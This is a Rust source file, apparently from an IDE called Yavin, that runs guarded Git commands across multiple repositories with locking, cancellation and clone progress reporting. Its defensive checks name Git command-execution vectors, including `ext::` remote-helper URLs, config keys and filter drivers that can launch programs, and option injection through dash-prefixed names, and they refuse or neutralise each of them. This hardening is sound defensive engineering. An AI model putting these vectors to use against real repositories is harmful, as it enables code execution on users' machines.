//! Generic, guarded Git executor with a multi-repository registry.
//!
//! Rust's job is small and declarative: track which repositories are open, and run
//! whatever `git` invocation TypeScript asks for, rejecting anything that could smuggle
//! an unauthorized flag past the intended subcommand. All git *business logic* --
//! argument construction, output parsing, state machines, sequencing -- lives in
//! `src/services/git/` on the TypeScript side. This mirrors how `terminal.rs` keeps PTY
//! mechanics in Rust and leaves everything else to xterm.js.
use ide_workspace::{
    file_tree::clean_path_str,
    process::{capture_until_cancelled, capture_within, ToolOutput, DEFAULT_TIMEOUT},
    recovery::{DiskState, Effect},
    resource_events::{Expectation, OperationKind},
    watcher,
};
use serde::Serialize;
use std::{
    collections::HashMap,
    fs,
    path::{Path, PathBuf},
    process::Command,
    sync::{
        atomic::{AtomicBool, AtomicUsize, Ordering},
        Arc, Mutex, MutexGuard, OnceLock, TryLockError,
    },
    time::Duration,
};
use tauri::{AppHandle, Emitter, State};

/// One open repository: its canonical root, its shared-repository identity (see
/// `discover_common_dir`), and a lock serializing Git invocations against this
/// worktree specifically. Each worktree has its own lock, so work in one worktree
/// never blocks another -- unlike the single global lock the previous single-repo
/// design used. `repository_id` is what lets two *different* worktrees of the same
/// repository still coordinate on the state they genuinely share (see `StashLocks`/
/// `NetworkLocks`) without serializing everything else against each other.
pub struct Repo {
    root: PathBuf,
    repository_id: String,
    lock: Mutex<()>,
    /// This worktree's absolute git dir, resolved once (`rev-parse --absolute-git-dir`
    /// never changes for an open worktree) instead of spawning a process per
    /// `repo_state()` call -- one of the six processes every refresh used to launch.
    git_dir: OnceLock<PathBuf>,
    /// How many open handles the windows hold on this worktree (GIT-1).
    ///
    /// Opening a worktree that is already open hands back the same entry and adds one hold;
    /// closing takes one away, and the entry goes only with the last of them. Before this,
    /// one editor closing its handle removed the entry and cancelled every job running
    /// against the repository -- including another editor's, which was left with a handle
    /// that no longer named anything.
    holds: AtomicUsize,
}

#[derive(Default)]
pub struct Repos(pub Mutex<HashMap<String, Arc<Repo>>>);

/// Serializes Git's stash-family operations (`push`/`apply`/`pop`/`drop`) across
/// every worktree of one repository, keyed by `repository_id`. `refs/stash` is the
/// one ref with no per-worktree partitioning at all (confirmed empirically -- a
/// stash pushed from one worktree is visible via `stash list` from every other), so
/// unlike almost every other mutation (which Git's own worktree-exclusivity
/// guarantee already keeps collision-free per branch), this genuinely needs
/// cross-worktree coordination. See the Git Operation Engine plan's empirical
/// verification section.
#[derive(Default)]
pub struct StashLocks(pub Mutex<HashMap<String, Arc<Mutex<()>>>>);

/// Serializes `fetch`/`pull`/`push` across every worktree of one repository, keyed by
/// `repository_id` -- remote-tracking refs are likewise not partitioned by worktree.
/// Scoped to the whole repository rather than per-remote: a deliberate simplification
/// (see the plan), not a correctness gap.
#[derive(Default)]
pub struct NetworkLocks(pub Mutex<HashMap<String, Arc<Mutex<()>>>>);

/// One registered, cancellable Git operation: which repository it belongs to (so
/// `git_close_repo` can cancel every job still running against a repository being
/// closed) and the flag `acquire_cancellable`/`capture` poll.
pub(crate) struct JobEntry {
    repo_id: String,
    cancel: Arc<AtomicBool>,
    /// Whether this job is a pure read (`Scope::Read`): a status, a log page, a diff, a
    /// blame. "Cancel" means the operation the user is waiting on, not the refresh that
    /// happened to be running beside it, so a read is left alone (GIT-03).
    reads_only: bool,
}

/// Every currently in-flight (or not-yet-started) cancellable Git operation, keyed by
/// an id the caller chooses -- mirrors `workbench::Jobs`, the identical pattern
/// already shipped for search cancellation.
#[derive(Default)]
pub struct GitJobs(pub Mutex<HashMap<String, JobEntry>>);

/// How many jobs of each kind may be registered at once -- defensive caps, not a queue.
///
/// They are counted apart because the two kinds arrive in different numbers (GIT-03). One
/// flat cap of 64 covered both, and a refresh across many worktrees is reads in bulk: the
/// panel asks for several fields per worktree and the window regaining focus asks for all
/// of them at once, so a workspace with enough worktrees filled the table and the reads
/// that did not fit failed -- a status, a graph page or a blame reporting an error about
/// Git operations the user had not started.
///
/// A read is short, takes no lock and runs with `GIT_OPTIONAL_LOCKS=0`, so a high
/// allowance costs little and is never reached by a legitimate refresh; one that does not
/// fit is asked for again by the next poll rather than lost. An operation is the opposite:
/// `RepoStore` runs one at a time per worktree, so more than a few registered at once
/// means something is wrong, and a low cap is what says so.
const MAX_GIT_READS: usize = 256;
const MAX_GIT_OPERATIONS: usize = 16;

/// Registers `id` as running against `repo_id` and returns the flag to pass through
/// `exec_on`. The same id registering again reuses its existing flag, so a stale retry
/// never forgets an already-requested cancellation.
fn register_job(
    jobs: &GitJobs,
    id: &str,
    repo_id: &str,
    reads_only: bool,
) -> Result<Arc<AtomicBool>, String> {
    let mut map = jobs.0.lock().map_err(|e| e.to_string())?;
    if !map.contains_key(id) {
        let (limit, same_kind) = if reads_only {
            (MAX_GIT_READS, map.values().filter(|e| e.reads_only).count())
        } else {
            (
                MAX_GIT_OPERATIONS,
                map.values().filter(|e| !e.reads_only).count(),
            )
        };
        if same_kind >= limit {
            return Err(if reads_only {
                "Too many Git reads in flight; this one will be asked for again".to_string()
            } else {
                "Too many Git operations in flight; wait for one to finish".to_string()
            });
        }
    }
    Ok(map
        .entry(id.to_string())
        .or_insert_with(|| JobEntry {
            repo_id: repo_id.to_string(),
            cancel: Arc::new(AtomicBool::new(false)),
            reads_only,
        })
        .cancel
        .clone())
}

/// Cancels jobs registered against `repo_id`: every one of them when the repository is
/// closing, so nothing keeps a `git` process alive against a worktree Yavin no longer
/// considers open, and only the ones that are not pure reads when a user presses Cancel.
///
/// The difference matters because a repository always has reads going: the five-second
/// poll, the watcher's refresh, a diff or a blame the editor asked for. Cancelling all of
/// them to stop one push made those reads fail as "Cancelled" -- a blame that emptied, a
/// graph page that stopped loading -- for something the user never asked to stop (GIT-03).
fn cancel_jobs_for_repo(jobs: &GitJobs, repo_id: &str, reads_too: bool) -> Result<(), String> {
    let map = jobs.0.lock().map_err(|e| e.to_string())?;
    for entry in map
        .values()
        .filter(|entry| entry.repo_id == repo_id && (reads_too || !entry.reads_only))
    {
        entry.cancel.store(true, Ordering::Relaxed);
    }
    Ok(())
}

/// Removes `id`'s entry from `jobs` on drop -- constructed right after
/// `register_job` succeeds, so the entry is removed on every exit path (success,
/// error, or early return) without relying on a manually-placed cleanup call that a
/// future change to `git_exec` could accidentally skip.
struct JobGuard<'a> {
    jobs: &'a GitJobs,
    id: String,
}
impl Drop for JobGuard<'_> {
    fn drop(&mut self) {
        if let Ok(mut map) = self.jobs.0.lock() {
            map.remove(&self.id);
        }
    }
}

/// Finds (or creates) the shared lock for `key` in `map`, without holding `map`'s own
/// mutex any longer than the lookup itself -- the returned `Arc` is what callers
/// actually wait on.
fn lock_for(
    map: &Mutex<HashMap<String, Arc<Mutex<()>>>>,
    key: &str,
) -> Result<Arc<Mutex<()>>, String> {
    Ok(map
        .lock()
        .map_err(|e| e.to_string())?
        .entry(key.to_string())
        .or_insert_with(|| Arc::new(Mutex::new(())))
        .clone())
}

/// Polls for the lock instead of blocking on it, so an operation queued behind
/// another is actually cancellable *before* it ever runs -- the same 20ms cadence
/// `ide_workspace::process::capture` already uses to poll a running process for
/// cancellation, so a cancel request is honored within one tick whether the
/// operation is waiting for a lock or already spawned. A poisoned lock (a previous
/// holder panicked while holding it) is recovered rather than left permanently
/// deadlocked -- safe here because every lock this guards is a plain `Mutex<()>`
/// with no data of its own that a panic could have left inconsistent.
fn acquire_cancellable<'a>(
    lock: &'a Mutex<()>,
    cancel: &AtomicBool,
) -> Result<MutexGuard<'a, ()>, String> {
    let start = std::time::Instant::now();
    loop {
        match lock.try_lock() {
            Ok(guard) => return Ok(guard),
            Err(TryLockError::Poisoned(poisoned)) => return Ok(poisoned.into_inner()),
            Err(TryLockError::WouldBlock) => {}
        }
        if cancel.load(Ordering::Relaxed) {
            return Err("Cancelled".into());
        }
        std::thread::sleep(ide_workspace::process::poll_interval(start.elapsed()));
    }
}

/// Which shared lock (if any) an operation needs beyond its own worktree's lock,
/// decided from the same already-validated subcommand/args `exec_on` has in hand --
/// never supplied by the TypeScript caller. Only the operations empirically confirmed
/// to touch state with no per-worktree partitioning take a `Stash`/`Network` scope;
/// everything else (including commit, branch creation, and every merge-family
/// operation) is `WorktreeLocal`, because Git itself refuses to let two worktrees
/// reference the same branch, so their ref-moving side effects can never collide
/// across worktrees to begin with.
enum Scope {
    /// A pure read: takes no worktree lock (so a refresh's parallel reads really run
    /// in parallel, and a diff/graph/status read is never stuck behind a running
    /// fetch/push/pull) and runs with `GIT_OPTIONAL_LOCKS=0` so it can never take
    /// `index.lock` from a concurrent mutation. Deliberately narrow: only argv shapes
    /// that cannot write anything, decided here -- anything not listed is not a read.
    Read,
    WorktreeLocal,
    Stash,
    Network,
}

/// A ceiling for work over the network, where no fixed deadline fits: a fetch of a large
/// repository on a slow link is minutes of real work, while a connection that has hung must
/// not hold a repository's lock for the rest of the session (GIT-3).
const NETWORK_TIMEOUT: Duration = Duration::from_secs(30 * 60);

/// How long an operation may run, by what it does (GIT-3). `None` for no deadline at all.
///
/// Every Git operation used to be killed after two minutes. That is generous for a read and
/// far too short for the rest: a push over a slow link, a commit whose hooks run a test suite,
/// a checkout of a huge tree. Killing one of those half-way through is worse than letting it
/// run -- it can leave the working tree or the index part-way through a change -- and the user
/// can already cancel it, which is the control that belongs to them rather than to a clock.
fn deadline_for(scope: Scope) -> Option<Duration> {
    match scope {
        // A read is quick, or something is wrong with it. The old default is already generous.
        Scope::Read => Some(DEFAULT_TIMEOUT),
        // As long as it takes, and stoppable at any moment.
        Scope::WorktreeLocal | Scope::Stash => None,
        Scope::Network => Some(NETWORK_TIMEOUT),
    }
}

fn operation_scope(subcommand: &str, rest: &[String]) -> Scope {
    match subcommand {
        "stash" => match rest.first().map(String::as_str) {
            Some("push") | Some("apply") | Some("pop") | Some("drop") | Some("clear") => {
                Scope::Stash
            }
            Some("list") | Some("show") => Scope::Read,
            _ => Scope::WorktreeLocal,
        },
        // `hash-object` is here because the allow-list refuses its `-w` form: without it the
        // command writes nothing and only prints an id (GIT-12.4). A write lock to name a file's
        // bytes would serialise every diff click behind every working-tree operation.
        "status" | "log" | "show" | "diff" | "blame" | "ls-files" | "for-each-ref"
        | "rev-parse" | "cat-file" | "check-ref-format" | "hash-object" => Scope::Read,
        // `git remote <verb> ...` can add/remove/rename; only the bare listing is a read.
        "remote" if rest.is_empty() || rest.first().map(String::as_str) == Some("get-url") => {
            Scope::Read
        }
        "worktree" if rest.first().map(String::as_str) == Some("list") => Scope::Read,
        "fetch" | "pull" | "push" => Scope::Network,
        _ => Scope::WorktreeLocal,
    }
}

#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
pub struct RepoInfo {
    pub repo_id: String,
    pub root: String,
    /// The repository this worktree belongs to: its canonicalised common directory (GIT-12.1).
    ///
    /// Two worktrees of one repository return the same value here, so the frontend can group them
    /// without recomputing the identity from path text -- which it cannot do correctly on Windows,
    /// where a drive letter's case, a short name and a UNC spelling are all the same directory.
    pub repository_id: String,
}

fn repo_of(state: &Repos, repo_id: &str) -> Result<Arc<Repo>, String> {
    state
        .0
        .lock()
        .map_err(|e| e.to_string())?
        .get(repo_id)
        .cloned()
        .ok_or_else(|| "This repository is no longer open. Reopen it and try again.".to_string())
}

/// Runs `git` with the hardening this app has always applied: no pager, no shell,
/// literal pathspecs, no interactive credential/editor prompts, and the same 16 MB
/// output cap the previous single-repo design enforced.
fn run(root: &Path, args: &[&str]) -> Result<ToolOutput, String> {
    run_command(
        root,
        args,
        None,
        Arc::new(AtomicBool::new(false)),
        false,
        true,
        Some(DEFAULT_TIMEOUT),
    )
}

/// EXT-33 E0.1 (F-G1): command-line `-c` overrides that disable every Git configuration key a
/// repository could set to make Git run a program as it reads the repository. Command-line `-c`
/// wins over `.git/config`, so a value planted there is overridden; an empty value clears the
/// key (for `credential.helper`, Git documents an empty value as resetting the helper list).
/// Per-driver `diff.<name>.textconv`/`command`, which are selected by the work tree's
/// `.gitattributes` and so cannot be named here, are disabled instead by the `--no-ext-diff`
/// and `--no-textconv` flags Yavin passes on every patch-producing command (`repository.ts`).
/// Hooks are not disabled here; an untrusted workspace is refused every operation that could run
/// one (`exec_on`), so none fires.
/// EXT-33 E0.1/E0.3 (F-G1): the fixed `-c` settings that neutralise every configuration key a
/// repository can use to make Git run a program. Shared with Yavin's own background bookkeeping
/// (`operations::git_dirty`) so both are hardened from one definition; see `git_harden`.
use ide_workspace::git_harden::{self, HARDENING};

/// EXT-33 E0.1 (F-G1): `-c` overrides emptying every filter driver (`filter.<name>.clean`,
/// `smudge`, `process`) and diff driver (`diff.<name>.textconv`, `command`) the configuration
/// defines. `.gitattributes` (the working tree's, or `.git/info/attributes`) picks a driver by
/// name, so no fixed list can cover them: they are read from the configuration, by a
/// `git config` that runs none of them, under the fixed `HARDENING`. A name the `-c` syntax
/// cannot spell (one holding `=`) refuses the operation rather than leave its driver live.
fn driver_overrides(root: &Path) -> Result<Vec<String>, String> {
    let mut args: Vec<&str> = HARDENING.to_vec();
    args.extend([
        "config",
        "-z",
        "--name-only",
        "--get-regexp",
        git_harden::DRIVER_REGEXP,
    ]);
    let listed = run_command(
        root,
        &args,
        None,
        Arc::new(AtomicBool::new(false)),
        true,
        false,
        Some(DEFAULT_TIMEOUT),
    )?;
    // `--get-regexp` exits 1 when nothing matches; anything else is a configuration Git could
    // not read, so nothing is assumed about its drivers.
    if listed.code != 0 && !(listed.code == 1 && listed.stdout.is_empty()) {
        return Err(format!(
            "Git could not read this repository's configuration: {}",
            listed.stderr.trim()
        ));
    }
    git_harden::driver_overrides_from(&listed.stdout)
}

/// A read-only Git command for Local Git's comparison with real Git (LG-09): the same hardened
/// runner, with optional locks off so that even `status` never writes the index.
pub(crate) fn run_read_only(root: &Path, args: &[&str]) -> Result<ToolOutput, String> {
    run_command(
        root,
        args,
        None,
        Arc::new(AtomicBool::new(false)),
        true,
        true,
        Some(DEFAULT_TIMEOUT),
    )
}

/// The top level of the repository `path` is in -- none when it is in none (or Git is missing).
pub(crate) fn toplevel_of(path: &Path) -> Option<PathBuf> {
    discover_toplevel(path).ok()
}

/// Like `run`, but pipes `input` to Git's stdin -- the only current use is feeding a
/// patch to `git apply` for hunk-level staging/unstaging/discarding -- and accepts a
/// real cancellation flag for use by `exec_on`, where an operation is actually
/// cancellable; internal bookkeeping calls (toplevel/common-dir discovery, repo
/// state) go through `run` above with a flag that's never set, since those aren't
/// user-cancellable operations. The patch is data Git parses, not a command or shell
/// input, so it needs no extra validation beyond the argv allow-list `apply` (like
/// every subcommand) already goes through.
fn run_command(
    root: &Path,
    args: &[&str],
    input: Option<String>,
    cancel: Arc<AtomicBool>,
    read_only: bool,
    harden: bool,
    deadline: Option<Duration>,
) -> Result<ToolOutput, String> {
    // Read before the command is built: the drivers' names come from the configuration itself.
    let drivers = if harden {
        driver_overrides(root)?
    } else {
        Vec::new()
    };
    let mut command = Command::new("git");
    command.current_dir(root);
    // EXT-33 E0.1 (F-G1): command-line `-c` settings take precedence over the repository's own
    // `.git/config`, so these neutralise every Git configuration key that can make Git run a
    // program while reading a repository -- the way a downloaded folder could run code when
    // merely opened. Applied to Yavin's own bookkeeping always, and to every operation in an
    // untrusted workspace; a trusted workspace keeps its own configuration, exactly as before.
    if harden {
        command.args(HARDENING).args(&drivers);
    }
    command
        .args(["--no-pager", "--literal-pathspecs"])
        .args(args)
        .env("GIT_TERMINAL_PROMPT", "0")
        .env("GIT_EDITOR", "true")
        // Pin Git's own diagnostic text to English, independent of the user's OS
        // locale: `discover_toplevel` below and TypeScript's `describeGitError` both
        // match specific English phrases in stderr, which a localized Git would never
        // produce, silently defeating both matchers.
        .env("LC_ALL", "C")
        .env("LANGUAGE", "C");
    if read_only {
        command.env("GIT_OPTIONAL_LOCKS", "0");
    }
    let result = match deadline {
        Some(limit) => capture_within(command, input, cancel, limit)?,
        None => capture_until_cancelled(command, input, cancel)?,
    };
    if result.truncated {
        return Err("Git output exceeded 16 MB; narrow the operation".into());
    }
    Ok(result)
}

/// Resolves any path inside a repository to that repository's true, canonical
/// top-level -- so a repo opened from a nested subfolder is always tracked and
/// operated on by its real root, never a partial view of it.
fn discover_toplevel(path: &Path) -> Result<PathBuf, String> {
    if !path.is_dir() {
        return Err("Not a directory".into());
    }
    let canonical = path
        .canonicalize()
        .map_err(|e| format!("Invalid path: {e}"))?;
    let discover = run(&canonical, &["rev-parse", "--show-toplevel"])?;
    if discover.code != 0 {
        return Err(if discover.stderr.contains("not a git repository") {
            "This folder is not a Git repository.".to_string()
        } else {
            discover.stderr.trim().to_string()
        });
    }
    PathBuf::from(discover.stdout.trim())
        .canonicalize()
        .map_err(|e| e.to_string())
}

/// Resolves any path inside a repository -- main worktree or linked worktree alike --
/// to that repository's *shared* Git directory (`--git-common-dir`). Unlike
/// `discover_toplevel`, which returns a different, worktree-specific root for each
/// linked worktree, this value is identical from every worktree of the same
/// repository, which is what makes it the correct key for `StashLocks`/
/// `NetworkLocks`: a linked worktree must never be mistaken for an independent
/// repository when deciding whether two operations share a lock.
fn discover_common_dir(path: &Path) -> Result<PathBuf, String> {
    if !path.is_dir() {
        return Err("Not a directory".into());
    }
    let canonical = path
        .canonicalize()
        .map_err(|e| format!("Invalid path: {e}"))?;
    let discover = run(&canonical, &["rev-parse", "--git-common-dir"])?;
    if discover.code != 0 {
        return Err(if discover.stderr.contains("not a git repository") {
            "This folder is not a Git repository.".to_string()
        } else {
            discover.stderr.trim().to_string()
        });
    }
    let reported = PathBuf::from(discover.stdout.trim());
    // Git reports a path relative to the queried directory when the common dir lies
    // under it (the common case); resolve against that directory, not the process's
    // own working directory, before canonicalizing.
    let absolute = if reported.is_absolute() {
        reported
    } else {
        canonical.join(reported)
    };
    absolute.canonicalize().map_err(|e| e.to_string())
}

/// Registers (or reuses) a repository whose top-level has already been resolved.
fn register_repo(repos: &Repos, toplevel: PathBuf) -> Result<RepoInfo, String> {
    let repo_id = clean_path_str(&toplevel);
    let mut guard = repos.0.lock().map_err(|e| e.to_string())?;
    if let std::collections::hash_map::Entry::Vacant(entry) = guard.entry(repo_id.clone()) {
        // Best-effort: fall back to this worktree's own root as its own repository
        // identity if the common-dir lookup somehow fails. That only means this
        // worktree's stash/network operations won't be coordinated with any sibling
        // worktree of the same repository -- every other guarantee in this file
        // (the security allow-list, this worktree's own lock) is unaffected.
        let repository_id = discover_common_dir(&toplevel)
            .map(|p| clean_path_str(&p))
            .unwrap_or_else(|_| repo_id.clone());
        entry.insert(Arc::new(Repo {
            root: toplevel.clone(),
            repository_id,
            lock: Mutex::new(()),
            git_dir: OnceLock::new(),
            holds: AtomicUsize::new(1),
        }));
    } else if let Some(open) = guard.get(&repo_id) {
        // Already open: the caller gets the handle that exists, and holds it too.
        open.holds.fetch_add(1, Ordering::Relaxed);
    }
    // Read the identity back from the handle rather than recomputing it, so a repository that was
    // already open reports the same value the first caller got even if the common-dir lookup has
    // started failing since -- the handle is the one source of truth for what this worktree
    // belongs to, and the fallback above is already baked into it.
    let repository_id = guard
        .get(&repo_id)
        .map(|open| open.repository_id.clone())
        .unwrap_or_else(|| repo_id.clone());
    drop(guard);
    Ok(RepoInfo {
        repo_id,
        root: clean_path_str(&toplevel),
        repository_id,
    })
}

#[tauri::command]
pub async fn git_open_repo(state: State<'_, Repos>, path: String) -> Result<RepoInfo, String> {
    let candidate = PathBuf::from(path);
    let toplevel = tauri::async_runtime::spawn_blocking(move || discover_toplevel(&candidate))
        .await
        .map_err(|e| e.to_string())??;
    register_repo(&state, toplevel)
}

/// Turns an existing folder into a Git repository (`git init`), for the "this folder is not a
/// repository" page. Refuses a folder that is already inside a repository: initialising there
/// would silently create a nested repository that shadows the real one.
fn init_repository(path: &Path) -> Result<PathBuf, String> {
    if !path.is_dir() {
        return Err("Not a directory".into());
    }
    let canonical = path
        .canonicalize()
        .map_err(|e| format!("Invalid path: {e}"))?;
    if discover_toplevel(&canonical).is_ok() {
        return Err("This folder is already inside a Git repository.".into());
    }
    let init = run(&canonical, &["init"])?;
    if init.code != 0 {
        return Err(init.stderr.trim().to_string());
    }
    discover_toplevel(&canonical)
}

/// Clones `url` into a new folder named `folder` inside `parent`, returning the new work
/// tree's root so the caller can open it like any other repository.
///
/// Separate from `git_exec` because there is no repository to run inside yet -- this is the
/// one Git command the app runs against a plain directory. The URL goes through the same
/// `is_safe_remote_url` gate as `remote add`: a clone URL reaches Git's transport layer in
/// exactly the same way, so `ext::` here would be arbitrary command execution too, and this
/// one runs the helper immediately rather than on some later fetch.
/// Removes what a clone had begun writing, when the clone is not going to finish (GIT-03).
///
/// Git tidies up after itself when it fails on its own -- a URL it cannot reach, a refusal
/// from the remote -- but not when it is killed, which is exactly what Cancel does to it, and
/// not when the machine stops. What is left then is a folder holding a half-fetched repository
/// that the next attempt refuses to clone into, because something is already there. The folder
/// did not exist before the clone began (`clone_repository` checks), so removing it takes
/// nothing of anyone else's.
fn remove_partial_clone(destination: &Path) {
    let _ = std::fs::remove_dir_all(destination);
}

/// One step of a clone's progress, as Git reports it on standard error (GIT-03).
///
/// A clone of a large repository takes minutes, and before this the window showed nothing at
/// all while it ran: no phase, no percentage, no way to stop it, and a folder left half-written
/// if it failed. Git already says all of this when asked with `--progress`; it was simply not
/// being read.
#[derive(Serialize, Clone, Debug, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct CloneProgress {
    /// The clone this belongs to: the id the window gave, which is also how it cancels.
    pub clone_id: String,
    /// Git's own name for the phase -- "Receiving objects", "Resolving deltas", "Updating files".
    pub phase: String,
    /// How far through that phase, when Git gives a percentage.
    pub percent: Option<u8>,
    /// The counts in brackets, when Git gives them: "1234/5678".
    pub counted: Option<String>,
}

/// Reads whatever Git has just written to standard error and keeps the last complete progress
/// line, if there is one.
///
/// Git rewrites one line in place, separating updates with a carriage return, and a chunk from
/// the pipe can hold several of those or stop in the middle of one. Only the last complete
/// update in the chunk is worth reporting -- the ones before it are already out of date -- and
/// a partial tail is kept for the next chunk to finish.
pub(crate) fn progress_from(
    buffer: &mut String,
    chunk: &str,
) -> Option<(String, Option<u8>, Option<String>)> {
    buffer.push_str(chunk);
    let mut last = None;
    // Updates are separated by \r, lines by \n; both end an update.
    while let Some(at) = buffer.find(['\r', '\n']) {
        let line: String = buffer.drain(..=at).collect();
        if let Some(parsed) = parse_progress(line.trim()) {
            last = Some(parsed);
        }
    }
    // What is left is an update Git has not finished writing; it stays for the next chunk. A
    // line that never ends (a tool that is not Git, writing without separators) cannot grow
    // without limit here, because the buffer is cleared once it is clearly not a progress line.
    if buffer.len() > 4096 {
        buffer.clear();
    }
    last
}

/// `Receiving objects:  42% (1234/5678), 1.42 MiB | 2.00 MiB/s` -> the phase, 42, "1234/5678".
fn parse_progress(line: &str) -> Option<(String, Option<u8>, Option<String>)> {
    let (phase, rest) = line.split_once(':')?;
    let phase = phase.trim();
    if phase.is_empty()
        || phase.len() > 64
        || !phase.chars().all(|c| c.is_ascii_alphanumeric() || c == ' ')
    {
        return None;
    }
    let percent = rest
        .split_once('%')
        .and_then(|(before, _)| before.trim().rsplit(' ').next()?.parse::<u8>().ok())
        .map(|value| value.min(100));
    let counted = rest
        .split_once('(')
        .and_then(|(_, after)| after.split_once(')'))
        .map(|(inside, _)| inside.to_string())
        .filter(|inside| {
            inside.len() <= 32
                && inside.contains('/')
                && inside.chars().all(|c| c.is_ascii_digit() || c == '/')
        });
    // A line with neither a percentage nor counts is not progress: it is an ordinary message
    // ("Cloning into 'x'...", a warning) that happens to hold a colon.
    (percent.is_some() || counted.is_some()).then(|| (phase.to_string(), percent, counted))
}

fn clone_repository(
    parent: &Path,
    url: &str,
    folder: &str,
    cancel: Arc<AtomicBool>,
    report: impl FnMut(String, Option<u8>, Option<String>) + Send + 'static,
) -> Result<PathBuf, String> {
    let mut report = report;
    if !is_safe_remote_url(url) {
        return Err(
            "That clone URL is not an accepted transport -- a remote helper such as `ext::` \
             runs an arbitrary program."
                .into(),
        );
    }
    // The folder is a single new name inside `parent`, never a path: a separator would let a
    // clone land outside the folder the user picked, and a leading `-` would be read as an
    // option by `git clone` itself.
    if folder.is_empty()
        || folder.starts_with('-')
        || folder.contains('/')
        || folder.contains('\\')
        || folder == "."
        || folder == ".."
        || folder.chars().any(char::is_control)
    {
        return Err("Enter a plain folder name for the clone.".into());
    }
    if !parent.is_dir() {
        return Err("Not a directory".into());
    }
    let canonical = parent
        .canonicalize()
        .map_err(|e| format!("Invalid path: {e}"))?;
    let destination = canonical.join(folder);
    if destination.exists() {
        return Err(format!("\"{folder}\" already exists in that folder."));
    }
    // `--` keeps a URL that begins with a dash from being read as an option, belt and braces
    // alongside the `is_safe_remote_url` check above. `--progress` because Git reports its
    // phases only when it is asked (its output here is not a terminal), and that report is
    // what the window shows while the clone runs (GIT-03).
    let mut command = Command::new("git");
    command
        .current_dir(&canonical)
        .args(["--no-pager", "--literal-pathspecs"])
        .args(["clone", "--progress", "--", url, folder])
        .env("GIT_TERMINAL_PROMPT", "0")
        .env("GIT_EDITOR", "true")
        .env("LC_ALL", "C")
        .env("LANGUAGE", "C");
    let mut tail = String::new();
    let cloned = ide_workspace::process::capture_watching_errors(
        command,
        cancel.clone(),
        Box::new(move |chunk: &[u8]| {
            // Git writes progress as ASCII; anything else in it is not progress.
            let text = String::from_utf8_lossy(chunk).to_string();
            if let Some((phase, percent, counted)) = progress_from(&mut tail, &text) {
                report(phase, percent, counted);
            }
        }),
    );
    let failed = |message: String| -> String {
        remove_partial_clone(&destination);
        message
    };
    let cloned = cloned.map_err(failed)?;
    if cloned.code != 0 {
        let said = cloned.stderr.trim();
        return Err(failed(if cancel.load(Ordering::Relaxed) {
            "Cancelled".to_string()
        } else if said.is_empty() {
            format!("The clone failed (exit code {}).", cloned.code)
        } else {
            said.to_string()
        }));
    }
    discover_toplevel(&destination).map_err(failed)
}

#[tauri::command]
// A Tauri command's arguments are the shape the window calls it with, so they cannot be
// gathered into a struct without changing that call; eight of them is what this one needs.
#[allow(clippy::too_many_arguments)]
pub async fn git_clone_repo(
    app: AppHandle,
    state: State<'_, Repos>,
    jobs: State<'_, GitJobs>,
    watch: State<'_, crate::Watch>,
    parent: String,
    url: String,
    folder: String,
    clone_id: String,
) -> Result<RepoInfo, String> {
    let parent = PathBuf::from(parent);
    // A clone is a job like any other, registered under the id the window chose, because the
    // repository it would be identified by does not exist yet. That id is how the window
    // cancels it -- `git_cancel_repo(clone_id)` -- and how it recognises its own progress
    // events (GIT-03).
    let cancel = register_job(&jobs, &clone_id, &clone_id, false)?;
    let _guard = JobGuard {
        jobs: &jobs,
        id: clone_id.clone(),
    };
    // A clone checks a whole tree out: what lands there as Git's index holds it is this
    // operation's, should the clone be inside the watched folder.
    let operation = watch.expected.begin(OperationKind::Git);
    let mut effects = Vec::new();
    if let Ok(canonical) = parent.canonicalize() {
        let destination = clean_path_str(canonical.join(&folder));
        operation.expect(destination.clone(), Expectation::GitClean);
        // For crash recovery: nothing there before, the clone after.
        effects.push(Effect::new(
            destination,
            DiskState::Absent,
            DiskState::Present,
        ));
    }
    let intent = crate::record_intent(&watch, operation.id(), OperationKind::Git, effects)?;
    let reporting = app.clone();
    let reported_id = clone_id.clone();
    let toplevel = tauri::async_runtime::spawn_blocking(move || {
        clone_repository(
            &parent,
            &url,
            &folder,
            cancel,
            move |phase, percent, counted| {
                let _ = reporting.emit(
                    "git-clone-progress",
                    CloneProgress {
                        clone_id: reported_id.clone(),
                        phase,
                        percent,
                        counted,
                    },
                );
            },
        )
    })
    .await
    .map_err(|e| e.to_string())
    .and_then(|cloned| cloned);
    operation.finish(&toplevel);
    if let Some(intent) = intent {
        intent.close();
    }
    register_repo(&state, toplevel?)
}

#[tauri::command]
pub async fn git_init_repo(state: State<'_, Repos>, path: String) -> Result<RepoInfo, String> {
    let candidate = PathBuf::from(path);
    let toplevel = tauri::async_runtime::spawn_blocking(move || init_repository(&candidate))
        .await
        .map_err(|e| e.to_string())??;
    register_repo(&state, toplevel)
}

#[tauri::command]
pub fn git_close_repo(
    state: State<'_, Repos>,
    jobs: State<'_, GitJobs>,
    repo_id: String,
) -> Result<(), String> {
    release_repo(&state, &jobs, &repo_id)
}

/// Gives up one hold on a worktree (GIT-1). The entry, its jobs and its watcher go with the
/// last hold; while anything else still holds it, nothing of it is touched.
fn release_repo(repos: &Repos, jobs: &GitJobs, repo_id: &str) -> Result<(), String> {
    let mut guard = repos.0.lock().map_err(|e| e.to_string())?;
    let Some(open) = guard.get(repo_id) else {
        return Ok(()); // Already gone: closing twice is not an error.
    };
    if open.holds.fetch_sub(1, Ordering::AcqRel) > 1 {
        return Ok(());
    }
    guard.remove(repo_id);
    drop(guard);
    // A running (or lock-queued) operation against this worktree should not keep a
    // `git` process alive once Yavin no longer considers the repository open. Here the
    // reads go too: there is nothing left for them to answer to.
    cancel_jobs_for_repo(jobs, repo_id, true)?;
    Ok(())
}

/// Every currently-active per-repository `.git` watcher (see
/// `ide_workspace::watcher::start_git_watcher`), keyed by `repository_id` --
/// mirrors `Repos`'s own shape. Registering a repository that's already watched
/// replaces its entry (dropping, and so stopping, the old watcher first): this is
/// how opening a second worktree of an already-watched repository re-registers
/// with the expanded worktree list, without TypeScript needing to track "is this
/// the first worktree" specially.
#[derive(Default)]
pub struct GitWatches(pub Mutex<HashMap<String, watcher::RecommendedWatcher>>);

/// The payload `git-changed` carries -- a bare classification, no Git data of its
/// own (TypeScript decides what to actually refresh; see the Git State &
/// Synchronization plan's Section Z). `worktree_root` is only present for the two
/// per-worktree kinds (`head`, `operation-state`); the three repository-shared
/// kinds (`refs`, `remotes`, `stash`) apply to every worktree of the repository.
#[derive(Serialize, Clone, Debug, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
struct GitChangeEvent {
